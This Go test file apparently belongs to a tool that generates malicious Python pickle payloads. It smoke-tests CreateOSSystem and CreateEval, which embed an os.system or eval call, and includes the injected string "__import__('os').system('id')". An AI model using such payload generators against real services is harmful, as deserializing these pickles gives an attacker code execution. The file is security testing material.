package pickle

import (
	"bytes"
	"testing"
)

// 冒烟：CreateOSSystem 生成 pickle 载荷，能反序列化回 opcode 序列。
func TestCreateOSSystem(t *testing.T) {
	payload, ok := CreateOSSystem("id")
	if !ok || len(payload) == 0 {
		t.Fatal("CreateOSSystem failed")
	}
	if !bytes.Contains(payload, []byte("system")) || !bytes.Contains(payload, []byte("id")) {
		t.Fatalf("payload 未包含注入内容: %q", string(payload))
	}
	ops, err := Disassemble(payload)
	if err != nil {
		t.Fatalf("Disassemble failed: %v", err)
	}
	if len(ops) == 0 {
		t.Fatal("Disassemble 返回空")
	}
	t.Logf("payload=%d bytes, ops=%d", len(payload), len(ops))
}

// 冒烟：CreateEval 走 builtins.eval。
func TestCreateEval(t *testing.T) {
	payload, ok := CreateEval("__import__('os').system('id')")
	if !ok || len(payload) == 0 {
		t.Fatal("CreateEval failed")
	}
	if !bytes.Contains(payload, []byte("eval")) {
		t.Fatalf("payload 未包含 eval: %q", string(payload))
	}
	t.Logf("eval payload = %d bytes", len(payload))
}
